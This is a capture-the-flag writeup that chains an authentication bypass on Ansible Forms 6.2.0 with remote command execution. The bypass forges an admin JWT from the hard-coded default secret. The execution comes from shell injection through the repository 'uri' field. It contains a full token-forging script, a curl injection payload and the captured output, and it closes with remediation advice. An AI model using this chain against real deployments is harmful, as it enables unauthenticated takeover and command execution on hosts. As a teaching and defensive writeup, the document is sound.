# Internal Ops Panel — Writeup

**Category:** Web / Auth Bypass + RCE
**Points:** 250
**Flag:** `BYPASS{bf9da2a504730797b533f9063c1d6923}`

## Recon

The challenge pointed at `http://52.64.166.37:20157/`, which redirected to a login page for a product called **Ansible Forms** — a self-hosted web UI that lets ops teams trigger Ansible playbooks/jobs from a form instead of SSHing into boxes by hand (matches the challenge flavor text exactly).

Checking the network tab on page load showed a handful of unauthenticated endpoints:

```
GET /api/v2/version        -> {"version":"6.2.0",...}
GET /build-info.json
GET /api/v2/auth/settings
GET /api/v2/app/config
```

So: **Ansible Forms v6.2.0**, confirmed version in hand. Time to go look for known weaknesses in that exact release rather than guess.

## Vulnerability research

Ansible Forms is open source (`ansibleforms/ansibleforms` on GitHub) and publishes its own GitHub Security Advisories. Two of them apply directly to `<= 6.2.0`:

**1. GHSA-g27f-cjvv-42rf / CVE-2026-73969 — Authentication bypass via hard-coded default JWT signing secret (CVSS 9.8)**

`server/config/auth.config.js`:

```js
export default {
  secret: process.env.ACCESS_TOKEN_SECRET || "j6fz%Q9S2YJC?x|u",
  jwtExpiration: process.env.ACCESS_TOKEN_EXPIRATION || "30m",
  ...
  jwtIssuer: process.env.ACCESS_TOKEN_ISSUER || "ansibleforms",
};
```

If the operator never sets `ACCESS_TOKEN_SECRET` (it's commented out in `.env.example`, so most installs never touch it), the server signs and verifies every JWT with that literal hard-coded string.

Worse, the passport-jwt strategy (`server/src/auth/auth_jwt.js`) only checks:

- the signature is valid for `authConfig.secret`, and
- `jwtPayload.access === true`

…and then does `done(null, jwtPayload)` directly — **no database lookup to confirm the user exists or actually has those roles.** Everything downstream (`server/src/lib/middleware.js`) just reads `req.user.user.roles` and `req.user.user.options` straight off the token:

```js
checkAdminMiddleware: req.user.user.roles.includes("admin")
checkSettingsMiddleware: req.user.user.options.showSettings
// etc.
```

So a token is trusted purely because it's *signed with the right secret* — and if that secret is a known public constant, anyone can mint an admin token out of thin air.

**2. GHSA-56pr-p4x6-mwm6 / CVE-2026-73968 — OS command injection in repository git operations (CVSS 7.2, needs repo-management rights)**

`server/src/models/repo.model.js` builds the git clone shell command by straight string interpolation of user-controlled fields:

```js
`${config.gitCloneCommand} -b ${branch} --verbose ${uri} ${name}`
```

run via `Cmd.executeSilentCommand(...)` with `shell: true`. None of `uri`, `branch`, or `name` are escaped or shell-quoted, so shell metacharacters in any of them execute as commands. On its own this needs an authenticated user with rights to manage repositories — which is exactly what advisory #1 hands you for free.

Confirmed the live target hadn't set a custom secret: hitting `/api/v2/config/env` (once authenticated) as admin showed `ACCESS_TOKEN_SECRET: {"set": false, ...}`.

## Exploitation

### Step 1 — Forge an admin JWT with the known default secret

I signed my own HS256 token client-side with Node's built-in `crypto` (no extra libraries), matching the payload shape the real login code produces (`{user: {username, type, roles, options}, access: true}`, issuer `ansibleforms`):

```js
const crypto = require('crypto');
const secret = "j6fz%Q9S2YJC?x|u"; // hard-coded default from auth.config.js

function b64url(obj) {
  return Buffer.from(JSON.stringify(obj)).toString('base64')
    .replace(/=/g,'').replace(/\+/g,'-').replace(/\//g,'_');
}

const header  = { alg: "HS256", typ: "JWT" };
const now     = Math.floor(Date.now()/1000);
const payload = {
  user: {
    username: "administrator",
    type: "local",
    roles: ["public", "admin"],
    options: {
      showSettings: true, showDesigner: true, showLogs: true,
      allowBackupOps: true, allowScheduledJobs: true, allowStoredJobs: true
    }
  },
  access: true,
  iat: now,
  exp: now + 86400,
  iss: "ansibleforms"
};

const signingInput = `${b64url(header)}.${b64url(payload)}`;
const sig = crypto.createHmac('sha256', secret).update(signingInput)
  .digest('base64').replace(/=/g,'').replace(/\+/g,'-').replace(/\//g,'_');

console.log(`${signingInput}.${sig}`);
```

Dropped the resulting token straight into the browser's `localStorage` under the key `token` (found by grepping the frontend bundle for `localStorage.setItem("token"`):

```js
localStorage.setItem("token", "<forged JWT>");
```

Reloading the app logged me in as `administrator` with full admin UI — Settings, Designer, Jobs — with **zero valid credentials**. Confirmed via API too:

```
GET /api/v2/profile  -H "Authorization: Bearer <forged JWT>"
200 OK
{"username":"administrator","type":"local","roles":["public","admin"],...}
```

### Step 2 — Command injection via a malicious "repository"

As admin, `POST /api/v2/repository/` lets you register a git repo for Ansible Forms to clone. I set the `uri` field to break out of the git command and chain in arbitrary shell:

```bash
curl -s -X POST "http://52.64.166.37:20157/api/v2/repository/" \
  -H "Authorization: Bearer <forged JWT>" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "pwn1",
    "description": "x",
    "branch": "",
    "uri": "https://example.com/repo.git; echo INJSTART; cat /flag* 2>&1; cat /root/flag* 2>&1; find / -maxdepth 3 -iname \"*flag*\" 2>&1; echo INJEND #"
  }'
```

The server kicks off its clone in the background and stores stdout in the repository row's `output` column. Reading it back:

```bash
curl -s "http://52.64.166.37:20157/api/v2/repository/" -H "Authorization: Bearer <forged JWT>"
```

```
"output": "Running command : git clone --verbose https://example.com/repo.git; echo INJSTART; cat /flag* 2>&1; ... INJEND # pwn1
Cloning into 'repo'...
fatal: repository 'https://example.com/repo.git/' not found
INJSTART
cat: '/flag*': No such file or directory
BYPASS{bf9da2a504730797b533f9063c1d6923}
/root/flag.txt
...
INJEND"
```

Flag captured.

## Root cause summary

| Trust assumption | Reality |
|---|---|
| "A validly-signed JWT means the user authenticated through our login flow" | The signing secret is a public, hard-coded fallback shipped in the source when no custom secret is configured — and nobody re-checks the token's claims against the database |
| "Repository URIs are just git remotes" | They're concatenated unescaped into a shell command (`shell: true`), so any shell metacharacter in `uri`/`branch`/`name` is attacker-controlled code execution |

Chained together: a completely unauthenticated attacker forges an admin session off a public constant, then uses that admin access to get command execution on the host — exactly "what it trusts that it really shouldn't."

## Remediation

- Set a strong, random `ACCESS_TOKEN_SECRET`; the app should refuse to start (or at least warn loudly) if it's unset or still equals the known default.
- Re-validate the token's claimed identity/roles against the database on every request instead of trusting the payload verbatim.
- Shell-escape or use `execFile`/argv-array execution (no `shell: true`) for git operations, and validate `uri`/`branch`/`name` against an allowlist pattern before use.